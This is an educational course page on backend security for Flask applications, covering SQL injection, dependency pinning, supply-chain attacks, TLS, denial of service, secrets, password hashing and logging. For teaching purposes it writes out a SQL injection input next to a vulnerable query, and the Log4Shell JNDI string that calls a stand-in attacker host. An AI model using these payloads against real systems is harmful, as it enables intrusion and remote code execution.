# Backend security

!!! objectives "What you'll learn"
    By the end of this page, you should be able to:

    - Manage dependencies safely (pinning, auditing) and recognise supply-chain attacks.
    - Secure communication with TLS, firewalls and API gateways.
    - Explain DoS and DDoS, and how to reduce their impact.
    - Handle secrets, least-privilege database access, password storage and logging correctly.

!!! prereq "Before you start"
    [Frontend security](02_frontend_security.md).

!!! question "Start with a problem"
    Your database leaks. If passwords were stored as plain text, or as a plain MD5 hash, every account is exposed, and so is every other site where students reused that password.

    Backend security covers protecting stored data, secrets, dependencies and the server itself.

---

## Why the backend is a bigger target

The backend is where all the data is. A frontend bug usually affects one user; a backend bug can expose every user at once.

It is also a stack of layers, and a hole in any one of them is enough:

| Layer | Example problem |
|---|---|
| Your code | SQL injection, a missing permission check |
| Libraries and framework (Flask, SQLAlchemy) | A known bug in an old version |
| Language runtime (Python) | An unpatched interpreter |
| Web server (Nginx, Gunicorn) | A misconfiguration that exposes files |
| Operating system | A missing security update |
| Cloud account and network | A database left open to the internet, a leaked access key |

This page goes through these from the inside out. At the end, [Defence in depth](#defence-in-depth) shows how the layers fit together.

---

## Your code: SQL injection

The most common backend hole is building a query by pasting user input into a string:

```python
# Dangerous: the email becomes part of the SQL
db.execute(f"SELECT * FROM users WHERE email = '{email}'")
```

If someone enters `' OR '1'='1` as their email, the query becomes `... WHERE email = '' OR '1'='1'`, which matches every user. Other inputs can delete tables.

The fix is to send the value **separately** from the SQL, so the database never treats it as code:

```python
# Safe: a parameterised query
db.execute("SELECT * FROM users WHERE email = ?", (email,))

# Also safe: the ORM builds parameterised queries for you
User.query.filter_by(email=email).first()
```

The same idea applies everywhere user input meets an interpreter: don't build shell commands, file paths or templates from raw input.

---

## Dependencies

Your Flask app runs far more code than you wrote. Installing Flask also installs Werkzeug, Jinja2, MarkupSafe, itsdangerous, click and blinker: its **transitive dependencies**. A bug in any of them is a bug in your app.

### Pin versions, and update on purpose

Pin exact versions in `requirements.txt`, so every install gives the same code:

```text
Flask==3.0.0
requests==2.31.0
SQLAlchemy==2.0.23
```

Pinning makes installs reproducible and stops an upstream release from breaking you without warning. The risk is pinning and forgetting: old versions collect known vulnerabilities. Update regularly in small steps, because one big upgrade after two years tends to cascade (a new `requests` needs a new `urllib3`, which needs a new `boto3`, which changes code you call).

Tools that help:

- `pip-audit` checks your installed packages against a database of known vulnerabilities.
- **GitHub Dependabot** opens pull requests to update vulnerable dependencies.
- `pip-compile` (from pip-tools) turns a short list of what you need into a fully pinned `requirements.txt`, including transitive dependencies.

### Supply-chain attacks

You are trusting every package's maintainers, and their accounts and build systems. Attackers target that trust:

- **Typosquatting:** publishing `reqests` and waiting for someone to mistype `requests`.
- **Taking over a package:** offering to help maintain a popular, neglected package, then adding malware. In 2018 a new maintainer of the npm package `event-stream` (about 2 million weekly downloads) added code that stole Bitcoin wallets.
- **The maintainer themselves:** in January 2022 the author of `colors.js` and `faker.js`, frustrated at companies using his unpaid work, published versions that printed garbage in an endless loop. Every project that installed the latest version that day broke.

The defences: pin versions and commit lock files, add dependencies only when you need them, check a package's maintainers and activity before installing it, and run `pip-audit` or Dependabot.

??? example "Case study: Log4Shell (2021)"
    `log4j` is a Java logging library used almost everywhere: enterprise software, Minecraft servers, cloud services. In December 2021 it turned out that if a log message contained text like `${jndi:ldap://attacker.example/a}`, log4j would contact that server, download Java code and **run it**.

    So an attacker only had to get that string logged, for example by sending it as their browser's `User-Agent`, to take over the server. It was rated 10 out of 10 for severity.

    Many organisations didn't know they used log4j at all: it was a dependency of a dependency. Knowing exactly what is in your dependency tree is part of security.

---

## The server and the network

### Keep everything patched

Apply security updates to the OS, web server, database and Redis, not just your Python packages. Forgotten servers, set up once and never updated, cause a large share of real breaches.

### Encrypt traffic with TLS

**TLS** (the S in HTTPS) stops anyone between the user and your server from reading or changing traffic, and proves to the browser that it is talking to your real server. Use TLS 1.2 or newer; 1.0 and 1.1 are retired.

Send an **HSTS** header so browsers always use HTTPS for your site, even if someone types `http://`:

```text
Strict-Transport-Security: max-age=31536000; includeSubDomains
```

Traffic between your own services (the app and the database, the app and Redis) should be encrypted too. If an attacker gets into your internal network, unencrypted internal traffic is easy to read.

### Expose as little as possible

Only the load balancer should be reachable from the internet. Everything else sits behind it on a private network:

```mermaid
flowchart LR
    I([Internet]) -->|443| LB[Load balancer]
    subgraph Private network
        LB --> App[App servers]
        App --> DB[(Database)]
        App --> R[(Redis)]
    end
```

Your database should never accept connections from the internet, only from your app servers. Cloud providers do this with private subnets and firewall rules ("security groups"). An **API gateway** or a reverse proxy such as Nginx in front of the app is a good place for TLS, rate limiting and request logging.

### Remote access over SSH

- Log in with SSH **keys**, and turn off password login.
- Turn off direct root login (`PermitRootLogin no`).
- Use `fail2ban` to block IP addresses after repeated failed logins.
- Never use Telnet or plain FTP, which send everything unencrypted. Use SSH and SFTP.

---

## Denial of service

Security has three goals, often called the **CIA triad**: **c**onfidentiality (only the right people can read data), **i**ntegrity (nobody can tamper with it) and **a**vailability (the service works when needed). A **denial-of-service (DoS)** attack targets availability: it tries to make your service unusable.

- A **DoS** comes from one source: flooding the server with requests, or sending slow or expensive ones. *Slowloris*, for example, opens many connections and sends headers very slowly, until the server has no connections left.
- A **distributed DoS (DDoS)** uses thousands or millions of hijacked devices (a *botnet*) at once. Attacks now reach terabits per second: GitHub was hit with 1.35 Tbps in 2018, and Cloudflare reported a 3.8 Tbps attack in 2024.

No single server can absorb that, so the defence has to happen before the traffic reaches you:

- Put a **CDN** or DDoS protection service (Cloudflare, Akamai, your cloud provider's) in front of the site. It spreads the traffic across data centres around the world.
- **Rate-limit** per IP address or per user, especially login and other expensive endpoints. In Flask, Flask-Limiter does this.
- A **web application firewall (WAF)** blocks known malicious request patterns.
- **Auto-scaling** adds servers under load. It buys time, but you pay for every extra server.

??? info "Deep dive: kinds of DDoS attack"
    | Type | How it works |
    |---|---|
    | Volume floods | Raw traffic (UDP, ICMP) that fills the network connection |
    | Protocol attacks | Abuse how TCP works, for example a *SYN flood* that leaves half-open connections |
    | Amplification | Send small requests with a forged sender address (the victim's) to public servers such as DNS resolvers, which send much larger replies to the victim. A 40-byte DNS query can produce a 3,000-byte reply |
    | Application layer | Requests that look legitimate, such as repeated searches or page loads. The hardest to tell apart from real users |

---

## Secrets

Your app needs secrets: the Flask `SECRET_KEY`, database passwords, API keys. They must never be in your code:

```python
# Wrong: this is in Git forever
SECRET_KEY = "supersecret123"
STRIPE_KEY = "sk_live_..."
```

Once a secret is committed, deleting it in a later commit doesn't help: it stays in Git history, and bots scan public repositories for keys within minutes. **If a secret leaks, revoke it and create a new one.**

Read secrets from the environment instead:

```python
import os
app.config["SECRET_KEY"] = os.environ["SECRET_KEY"]
```

| Where | What to use |
|---|---|
| Your laptop | A `.env` file, listed in `.gitignore` (python-dotenv loads it) |
| GitHub Actions and other CI | The platform's secret variables |
| Production | Environment variables on the host, or a secrets manager such as AWS Secrets Manager or HashiCorp Vault |

GitHub's secret scanning, and pre-commit tools such as `gitleaks`, catch keys before or after they are committed.

### The database account

Your app shouldn't connect as the database's admin user (`root`, `postgres`). Create a user that can only do what the app needs (usually read and write its own tables, but not drop them), and use a more powerful one only for migrations. If the app is compromised, the attacker gets only that limited access.

---

## Passwords

### What to require from users

The US standards body NIST publishes password guidelines (SP 800-63B). They overturned several old habits:

| Old habit | Current advice | Why |
|---|---|---|
| Force a change every 90 days | Only when there's a sign of compromise | People just change `Password1` to `Password2` |
| Require an uppercase letter, number and symbol | Don't impose composition rules | Produces predictable patterns like `P@ssw0rd!` |
| Short maximum length | Allow at least 64 characters, including spaces | Long passphrases are both strong and memorable |
| Security questions | Don't use them | The answers are often public or guessable |

Instead:

- Require a **minimum length** (8 characters at the very least; the 2025 revision asks for 15 when the password is the only login factor).
- **Reject known-breached passwords**, using a list such as Have I Been Pwned's.
- **Rate-limit** login attempts.
- **Offer two-factor authentication**, preferably an authenticator app or security key rather than SMS, which can be stolen by swapping the victim's SIM.

### How to store them

Never store the password itself, and never in a form you can decrypt. Store a **password hash**:

- **Hash** it: a one-way function, so the database never contains the password.
- **Salt** it: add a random value per user before hashing, so two users with the same password get different hashes, and precomputed tables of common passwords ("rainbow tables") are useless.
- Use a **slow** algorithm: bcrypt, scrypt or Argon2. Plain SHA-256 and MD5 are designed to be fast, so a GPU can try billions of guesses per second against them.

You don't have to build any of this yourself. Werkzeug, which comes with Flask, does all three:

!!! mistake "Common mistake: telling attackers which part of a login was wrong"
    Replies like "No account with that email" and "Wrong password" let an attacker find out which emails are registered, and then target just those. Return the same message for both cases, such as "Invalid email or password", with the same status code. Apply the same idea to "forgot password" forms.

## Worked example: hashing passwords with Werkzeug

``` { .python title="passwords.py" }
from werkzeug.security import generate_password_hash, check_password_hash

h1 = generate_password_hash("hunter2")
h2 = generate_password_hash("hunter2")     # same password, new random salt

print(h1[:60] + "...")
print(h2[:60] + "...")
print("same hash?      ", h1 == h2)
print("right password? ", check_password_hash(h1, "hunter2"))
print("wrong password? ", check_password_hash(h1, "Hunter2"))
```

Save it and run `python passwords.py`.

**Output:**

```text
scrypt:32768:8:1$tBzIGkC8hygVN3so$49bb5be7b9e188a7e7cc34b6b7...
scrypt:32768:8:1$cZUhIg4ekomNkCL4$311644d20632087b8214de5e9b...
same hash?       False
right password?  True
wrong password?  False
```

!!! tip "What to notice"
    - The same password gives **different** hashes because each gets a random **salt** (the part between `$` signs). Identical passwords don't look identical in a leaked database.
    - `scrypt:32768:8:1` records the algorithm and cost, so `check_password_hash` knows how to verify it later.
    - You never "decrypt" a hash; you hash the login attempt and compare. Your hashes will differ from these because the salts are random.

---

## Logging

Logs tell you what happened after something goes wrong, and can warn you while it is happening.

**Do log:** logins (successful and failed), password and permission changes, admin actions, access-denied errors, server errors, and for each request the time, endpoint, status code and duration.

**Never log:** passwords (even wrong ones), session cookies, JWTs, API keys, full card or ID numbers, or whole request bodies that may contain them. Anyone who can read the logs could reuse a logged token.

Use log levels (`DEBUG`, `INFO`, `WARNING`, `ERROR`, `CRITICAL`) and keep production at `INFO` or above; debug logging everything costs storage and buries the useful lines.

With more than one server, send all logs to one place (for example Grafana Loki or the ELK stack, covered in [Monitoring](../week11/08_monitoring_and_measuring.md)) and set alerts on patterns such as a burst of failed logins from one IP address.

??? info "Deep dive: retention, rotation and security monitoring"
    - **Retention:** audit and security logs often must be kept for one to seven years by law; debug logs for days or weeks.
    - **Rotation:** on each server, `logrotate` compresses and deletes old log files so the disk doesn't fill up. Ship them to central storage first.
    - **SIEM** (security information and event management) tools combine logs from many sources to spot attacks, such as a failed login followed by a successful one from another country five minutes later.
    - **Sampling:** very busy services may log only a fraction of successful requests to save cost, but always log errors and security events.

---

## Deployment

A CI/CD pipeline (such as GitHub Actions) that tests and deploys every change is good for security: every deploy is the same, it is recorded, and you can run `pip-audit`, secret scanning and tests on every commit and block the deploy if they fail.

The pipeline itself holds your deployment keys, so protect it: store keys only as the platform's secrets, review third-party actions before using them, and never let untrusted input such as a pull request title end up in a shell command.

---

## Defence in depth

No single measure is enough. Layer them, so that when one fails the next still holds:

```mermaid
flowchart TD
    I([Internet]) --> A["CDN / DDoS protection<br/><small>Cloudflare, Akamai</small>"]
    A --> B["WAF<br/><small>web application firewall</small>"]
    B --> C["Load balancer<br/><small>TLS termination, rate limiting</small>"]
    C --> D["Application server<br/><small>input validation, authentication, authorisation, CSRF protection</small>"]
    D --> E["Application code<br/><small>parameterised queries, output encoding, secure sessions</small>"]
    E --> F[("Database<br/><small>least-privilege user, encrypted connections and storage, no public access</small>")]
    F --> G["Infrastructure<br/><small>SSH keys only, secrets vault, automatic patching, audit logs</small>"]
```

*Defence in depth: an attacker must get past every layer, so one mistake is not fatal.*

## Summary

!!! takeaways "Remember"
    - Pin versions (`requirements.txt`) and audit them (`pip-audit`, Dependabot). Upgrade on purpose, not by accident.
    - Log4Shell and the faker.js sabotage showed that one dependency can compromise everything that uses it.
    - Secrets go in environment variables or a secrets manager, never in Git. Rotate any secret that leaks.
    - Hash passwords with bcrypt or argon2 (salted and slow). Follow NIST: favour long passphrases and breach checks over forced complexity rules.
    - Use parameterised queries or the ORM to prevent SQL injection, and give the app's database user only the permissions it needs.

### Checklist for your project

- [ ] All queries go through the ORM or use parameters.
- [ ] `requirements.txt` is pinned, and `pip-audit` reports nothing serious.
- [ ] `SECRET_KEY` and every password come from the environment, and `.env` is in `.gitignore`.
- [ ] Passwords are stored with `generate_password_hash`.
- [ ] Login is rate-limited.
- [ ] Logs contain no passwords or tokens.
- [ ] The database is not reachable from the internet.

## Check yourself

Try to answer before opening each answer.

!!! quiz "Question 1"
    You accidentally pushed `SECRET_KEY` and a database password to a public GitHub repo, then deleted the file in a new commit. Are you safe?

    ??? success "Show answer"
        No. The secrets are still in Git history and may already have been copied by scanners. **Rotate** them immediately (new key and password), then remove them from history if you want to, and move secrets to environment variables.

!!! quiz "Question 2"
    What's wrong with `db.execute(f"SELECT * FROM users WHERE email = '{email}'")`?

    ??? success "Show answer"
        SQL injection: an input like `' OR '1'='1` changes the query's meaning. Use parameters (`db.execute("... WHERE email = ?", (email,))`) or the ORM (`User.query.filter_by(email=email)`).

!!! quiz "Question 3"
    Why is SHA-256 alone a poor choice for storing passwords?

    ??? success "Show answer"
        It's built to be *fast*, so attackers can try billions of guesses per second, and without a salt identical passwords give identical hashes. Use a slow, salted password hash such as bcrypt or argon2.
